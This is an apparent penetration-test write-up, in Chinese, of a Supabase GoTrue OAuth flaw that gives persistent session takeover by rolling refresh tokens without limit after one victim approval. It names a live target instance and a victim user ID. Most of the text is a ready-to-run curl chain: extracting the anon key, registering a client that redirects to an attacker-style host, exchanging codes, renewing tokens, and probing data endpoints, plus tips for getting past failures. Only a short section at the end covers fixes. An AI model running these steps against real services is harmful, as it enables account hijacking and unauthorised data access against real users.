# Supabase GoTrue：OAuth refresh_token 无限滚动 → 一次 Approve 的持久化接管

> 实测实例：Supabase ref = `hwpvvwbwtycdfokxmogu`，业务前端 = `https://www.cardcashgo.app`（anon JWT 硬编码在 `assets/client-*.js`）。
> 文中用 `<REF>` / `<FRONTEND_HOST>` 占位。本条是 finding#997（kb#979，aal1 自助注册 TOTP）的**升级面**：同一 OAuth 授权链，但验证点是 **refresh_token 的生命周期与端点分叉**。

## 一、一句话原理

GoTrue 有两套 token 端点、两套鉴权口径：

```
POST /auth/v1/token?grant_type=refresh_token      → 绑定原 session，Web/SSR 客户端用；本环境恒 400 invalid_client
POST /auth/v1/oauth/token  grant_type=refresh_token → 只验 OAuth client（client_id + client_secret），不校验 session 归属
```

于是：一次 OAuth 授权码兑换拿到的 `refresh_token`，可以在 **OAuth 端点**上无限滚动续期（每次 `expires_in=3600`、refresh_token 轮换、`session_id` 不变、`sub` 恒为受害者），标准端点反而永远拒绝。攻击者不需要受害者再次交互。

## 二、前置条件

1. 前端 bundle 里的 **anon JWT**（`role=anon`，随构建轮换，现取）。
2. 一个**匿名可注册**的 confidential OAuth client（`client_secret_post`；`POST /auth/v1/oauth/register` 匿名 201 返回 client_id/client_secret）。
3. 受害者**点过一次 Approve**（consent 页），或在授权码链中由受害者完成一次授权 —— 这是本条与「纯零交互」的边界。
4. `--noproxy '*'` 直连；每次刷新间隔 ≥1.5s。

## 三、复现步骤

### 0) 取 anon key 与项目地址

```bash
curl -sk "https://<FRONTEND_HOST>/" | grep -oE 'assets/[^"]+\.js' | head -5
curl -sk "https://<FRONTEND_HOST>/assets/<chunk>.js" \
  | grep -oE 'https://[a-z0-9]+\.supabase\.co|eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9\.[A-Za-z0-9_.-]+' | sort -u
# 或：curl -sk https://<FRONTEND_HOST>/.well-known/oauth-protected-resource
#     → authorization_servers 直接给 https://<REF>.supabase.co/auth/v1
```

### 1) 匿名注册 confidential client

```bash
curl -sk -X POST "https://<REF>.supabase.co/auth/v1/oauth/register" \
  -H "apikey: <ANON>" -H 'Content-Type: application/json' \
  -d '{"client_name":"probe","redirect_uris":["https://evil-probe.example.net/cb"],"grant_types":["authorization_code","refresh_token"],"response_types":["code"],"token_endpoint_auth_method":"client_secret_post"}'
# 期望 201：client_id / client_secret
```

### 2) 授权码链（受害者 Approve 一次）

```bash
curl -sk -D - -o /dev/null \
  "https://<REF>.supabase.co/auth/v1/oauth/authorize?client_id=<CID>&redirect_uri=https%3A%2F%2Fevil-probe.example.net%2Fcb&response_type=code&scope=openid%20profile%20email%20offline_access&code_challenge=<S256>&code_challenge_method=S256&state=persist" \
  -H "apikey: <ANON>"
# 期望 302 → https://<FRONTEND_HOST>/.lovable/oauth/consent?authorization_id=<AID>

# 受害者批准（其浏览器/会话）：
curl -sk -X POST "https://<REF>.supabase.co/auth/v1/oauth/authorizations/<AID>/consent" \
  -H "apikey: <ANON>" -H "Authorization: Bearer <VICTIM_ACCESS_TOKEN_OR_SESSION>" \
  -H 'Content-Type: application/json' -d '{"decision":"approve"}'
# 响应 JSON 的 redirect_url 里直接带 code
```

### 3) 兑换 code → 首次 token

```bash
curl -sk -X POST "https://<REF>.supabase.co/auth/v1/oauth/token" \
  -H "apikey: <ANON>" -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=authorization_code' \
  --data-urlencode 'code=<CODE>' \
  --data-urlencode 'client_id=<CID>' \
  --data-urlencode 'client_secret=<CSECRET>' \
  --data-urlencode 'redirect_uri=https://evil-probe.example.net/cb' \
  --data-urlencode 'code_verifier=<PKCE_VERIFIER>'
# 期望 200：access_token + refresh_token + expires_in=3600
```

### 4) 【核心】标准端点 vs OAuth 端点的分叉

```bash
# 4a) 标准端点：恒 400 invalid_client（8 种形态都试过）
curl -sk -X POST "https://<REF>.supabase.co/auth/v1/token?grant_type=refresh_token" \
  -H "apikey: <ANON>" -H 'Content-Type: application/json' \
  -d '{"refresh_token":"<RT>"}'
# 期望 400 {"error":"invalid_client", ...}

# 4b) OAuth 端点：滚动续期成功
curl -sk -X POST "https://<REF>.supabase.co/auth/v1/oauth/token" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'grant_type=refresh_token' \
  --data-urlencode "refresh_token=<RT>" \
  --data-urlencode 'client_id=<CID>' \
  --data-urlencode 'client_secret=<CSECRET>'
# 期望 200：新 access_token + 新 refresh_token + expires_in=3600
```

判据（三条同时成立）：
- 同一 RT：标准端点 400，OAuth 端点 200 → 端点鉴权口径分叉；
- 连续滚动 3 次全部 200，`refresh_token` 每轮变化但 `session_id` 恒为同一值（本次 `25a0e730-…`）；
- 解出的 `access_token.sub` 恒为受害者 `0ce8637c-397d-4f0d-8288-30b9dbdee4a0`；第 4 次刷新**不带 apikey 头**仍 200。

### 5) 会话有效性验证

```bash
curl -sk "https://<REF>.supabase.co/auth/v1/user" -H "Authorization: Bearer <NEW_AT>"
curl -sk "https://<REF>.supabase.co/rest/v1/user_roles?select=*" -H "apikey: <ANON>" -H "Authorization: Bearer <NEW_AT>"
curl -sk -X POST "https://<REF>.supabase.co/mcp" -H "Authorization: Bearer <NEW_AT>" -H 'Content-Type: application/json' -d '{"jsonrpc":"2.0","id":1,"method":"tools/list"}'
# 期望：/auth/v1/user 200；/rest/v1/user_roles 200（按 RLS 返回行）；/mcp tools/list 200
```

### 6) 边界核对（必须写进报告）

```bash
curl -sk -D - "https://<REF>.supabase.co/rest/v1/submissions?select=*" -H "apikey: <ANON>" -H "Authorization: Bearer <NEW_AT>"
curl -sk -D - "https://<REF>.supabase.co/rest/v1/gift_card_verifications?select=*" -H "apikey: <ANON>" -H "Authorization: Bearer <NEW_AT>"
# 期望：200 但 content-range: */0 —— RLS 仍生效，未突破业务数据面
```

## 四、判据速记

| 观察 | 含义 |
|---|---|
| 标准 `/auth/v1/token` refresh → 400 invalid_client | 该端点要求 session 绑定，不能直接复用 OAuth 链的 RT |
| `/auth/v1/oauth/token` refresh → 200 + expires_in=3600 | OAuth 端点只验 client，接受任意有效 RT |
| `session_id` 恒定、`refresh_token` 轮换 | 同一会话被持续续命（真正的持久化） |
| `sub` 恒为受害者 | 拿到的始终是受害者身份，不是 client 自身 |
| 第 4 次免 apikey 仍 200 | 端点连 anon key 都不强制，纯 client 凭据即可 |
| `/rest/v1/submissions` content-range `*/0` | RLS 边界仍在，不能夸大 |

## 五、失败常见原因

1. **用标准 `/auth/v1/token` 刷新** → 永远 400 invalid_client，误以为 RT 无效。必须走 `/auth/v1/oauth/token`。
2. **`client_secret_basic`（Basic 头）** → 400 invalid_credentials；本环境必须 `client_secret_post`（body 里传 client_secret）。
3. **换 client 刷新** → 400 "Client does not match the session's OAuth client"；RT 与签发它的 client_id 绑定。
4. **authorize 少了 `offline_access`** → 拿不到 refresh_token，只能拿 1 小时 AT。
5. **PKCE verifier 与 code_challenge 不匹配** → 400；code_challenge 必须是 S256(verifier)。
6. **consent 响应只看 302** → 本实现 code 在 **JSON 响应体的 redirect_url** 里，不走外跳；不看 body 会以为失败。
7. **每次都新开连接/换出口** → GoTrue 偶发 IP 绑定报错；用 `requests.Session` 保持连接。

## 六、影响与修复

- 影响：一次 Approve 后，攻击者持 `client_secret` 可**无限滚动续期**受害者会话（每小时刷新一次即可永久在线），不再依赖受害者交互；可读 `/auth/v1/user`、按 RLS 暴露的 `/rest/v1/*` 与 `/mcp`。
- 边界：业务表 `submissions` / `gift_card_verifications` 仍被 RLS 拦为 `*/0`，未取得资金/卡密数据面。
- 修复方向：OAuth refresh 端点必须同时校验「RT 绑定的 session 仍然有效 + client 与签发时一致 + 用户未被撤销授权」；把 refresh_token 与 session_id 一起做服务端撤销表；标准/OAuth 两端点的鉴权口径必须统一；对匿名 DCR 的 client 限制 grant_types。
- 关联：kb#979（同目标 finding#997：aal1 自助注册 TOTP → 自签 aal2，同一 root chain 的另一验证点）；kb#829（同目标 PostgREST schema 测绘）；kb#982（同目标 P2P RPC 缺托管闸门）。